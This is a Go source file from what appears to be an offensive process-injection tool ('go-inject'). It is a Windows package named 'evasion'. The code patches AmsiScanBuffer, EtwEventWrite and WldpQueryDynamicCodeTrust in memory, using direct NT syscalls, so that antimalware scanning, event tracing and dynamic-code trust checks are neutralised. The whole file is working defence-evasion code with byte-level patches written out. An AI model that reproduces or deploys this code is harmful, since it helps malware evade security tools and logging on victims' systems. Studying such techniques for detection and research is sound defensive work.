//go:build windows

// Package evasion provides AMSI/ETW/WLDP patching, ntdll unhooking, and
// sandbox/debugger checks. All memory operations use direct NT syscalls.
package evasion

import (
	"go-inject/internal/winsys"
	"syscall"
	"unsafe"
)

var (
	modKernel32      = syscall.NewLazyDLL("kernel32.dll")
	modNtdll         = syscall.NewLazyDLL("ntdll.dll")
	procGetModHandle = modKernel32.NewProc("GetModuleHandleW")
	procGetProcAddr  = modKernel32.NewProc("GetProcAddress")
	procLoadLibraryA = modKernel32.NewProc("LoadLibraryA")
)

// PatchAll patches AMSI, ETW, and WLDP in the current process to neutralise
// runtime scanning hooks. Called after Unhook() so patches go through clean stubs.
func PatchAll() {
	patchAMSI()
	patchETW()
	patchWLDP()
}

// patch writes bytes to addr after temporarily making it writable via a direct
// NtProtectVirtualMemory syscall. PAGE_EXECUTE_READWRITE (0x40) → patch → restore.
func patch(addr uintptr, bytes []byte) {
	sz := uintptr(len(bytes))
	var old uint32
	base := addr
	winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
		0x40, uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
	for i, b := range bytes {
		*(*byte)(unsafe.Pointer(addr + uintptr(i))) = b
	}
	winsys.DoSyscall(winsys.SSNNtProtectVirtualMemory,
		^uintptr(0), uintptr(unsafe.Pointer(&base)), uintptr(unsafe.Pointer(&sz)),
		uintptr(old), uintptr(unsafe.Pointer(&old)), 0, 0, 0, 0, 0, 0)
}

func resolveProc(dll, proc string) uintptr {
	dllNameW, _ := syscall.UTF16PtrFromString(dll)
	mod, _, _ := procGetModHandle.Call(uintptr(unsafe.Pointer(dllNameW)))
	if mod == 0 {
		nameA := append([]byte(dll), 0)
		mod, _, _ = procLoadLibraryA.Call(uintptr(unsafe.Pointer(&nameA[0])))
	}
	if mod == 0 {
		return 0
	}
	nameA := append([]byte(proc), 0)
	addr, _, _ := procGetProcAddr.Call(mod, uintptr(unsafe.Pointer(&nameA[0])))
	return addr
}

// patchAMSI patches AmsiScanBuffer to return AMSI_RESULT_CLEAN immediately.
// Patch: xor eax,eax; ret  (3 bytes)
func patchAMSI() {
	addr := resolveProc("amsi.dll", "AmsiScanBuffer")
	if addr != 0 {
		patch(addr, []byte{0x31, 0xC0, 0xC3})
	}
}

// patchETW patches EtwEventWrite to return immediately.
// Patch: ret  (1 byte)
func patchETW() {
	addr := resolveProc("ntdll.dll", "EtwEventWrite")
	if addr != 0 {
		patch(addr, []byte{0xC3})
	}
}

// patchWLDP patches WldpQueryDynamicCodeTrust to return S_OK (0) immediately.
// Patch: xor eax,eax; ret  (3 bytes)
func patchWLDP() {
	addr := resolveProc("wldp.dll", "WldpQueryDynamicCodeTrust")
	if addr != 0 {
		patch(addr, []byte{0x31, 0xC0, 0xC3})
	}
}
